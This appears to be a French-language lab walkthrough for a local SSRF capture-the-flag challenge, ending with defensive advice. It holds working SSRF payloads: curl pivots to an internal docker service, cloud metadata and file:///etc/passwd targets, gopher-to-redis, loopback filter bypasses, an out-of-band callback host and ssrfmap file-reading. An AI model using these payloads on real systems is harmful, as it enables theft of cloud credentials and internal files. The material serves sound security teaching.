# Server-Side Request Forgery (SSRF)

Challenge cible : **http://localhost:5005/** (Aperçu de lien). Il existe aussi un service `ssrf-internal`, **non exposé au host**, joignable uniquement depuis le réseau docker.

## Comment ça marche

Une fonctionnalité serveur fait une requête HTTP vers une URL que TU contrôles (ici "aperçu de lien"). Le serveur a souvent accès à des ressources que toi, depuis l'extérieur, n'as pas : réseau interne, API de métadonnées cloud, services d'admin non exposés. En lui faisant demander CETTE URL-là à ta place, tu "pivotes" à travers lui.

## 1. Confirmer la vulnérabilité

```bash
curl -s "http://localhost:5005/?url=http://example.com"
```

Le contenu de la page distante apparaît dans la réponse → le serveur fait bien des requêtes sortantes pour toi.

## 2. Pivoter vers le réseau interne

Le service `ssrf-internal` tourne sur le réseau docker, accessible par son nom de service (`ssrf-internal`) depuis `ssrf-public`, mais pas depuis ta machine :

```bash
curl -s "http://localhost:5005/?url=http://ssrf-internal:5000/internal/status"
curl -s "http://localhost:5005/?url=http://ssrf-internal:5000/internal/flag"
```

Le flag est renvoyé dans le JSON.

## 3. Cibles classiques en dehors de ce challenge (connaissances générales)

```
http://127.0.0.1/                          # service local au serveur lui-même
http://169.254.169.254/latest/meta-data/   # métadonnées AWS EC2 (clés IAM temporaires !)
http://169.254.169.254/metadata/v1/        # DigitalOcean
http://metadata.google.internal/           # GCP (nécessite souvent un header Metadata-Flavor: Google)
http://localhost:6379/                     # redis interne sans auth
file:///etc/passwd                          # si le schéma file:// n'est pas bloqué
gopher://127.0.0.1:6379/_...               # SSRF -> protocole gopher pour parler à redis/memcached brut
```

## 4. Contourner un filtre d'URL naïf

Si l'appli bloque juste la chaîne "localhost" ou "127.0.0.1" :

```
http://127.1/
http://0.0.0.0/
http://[::1]/                       # IPv6 loopback
http://0x7f000001/                  # 127.0.0.1 en hexadécimal
http://2130706433/                  # 127.0.0.1 en décimal
http://localtest.me/                # résout vers 127.0.0.1 publiquement
http://attacker.tld@127.0.0.1/      # trompe un parsing d'URL naïf
http://127.0.0.1.nip.io/            # wildcard DNS vers l'IP indiquée
# redirection HTTP : héberger une URL qui 302 vers la cible interne,
# si le serveur suit les redirections sans revalider le nouvel hôte
```

## 5. Outils

```bash
# Burp Collaborator / interactsh pour détecter un SSRF "blind" (pas de reponse visible)
curl -s "http://localhost:5005/?url=http://TON-SOUS-DOMAINE.oast.site/"

# ssrfmap pour automatiser l'exploitation une fois confirmée
ssrfmap -r request.txt -p url -m readfiles
```

## À retenir pour se défendre

- Liste blanche stricte de domaines/IPs autorisés pour les requêtes sortantes serveur.
- Bloquer les plages d'IP privées/loopback/link-local (`10.0.0.0/8`, `172.16.0.0/12`, `192.168.0.0/16`, `127.0.0.0/8`, `169.254.0.0/16`) au niveau réseau, pas seulement en filtrant la chaîne.
- Désactiver les redirections automatiques, ou revalider la cible après chaque redirection.
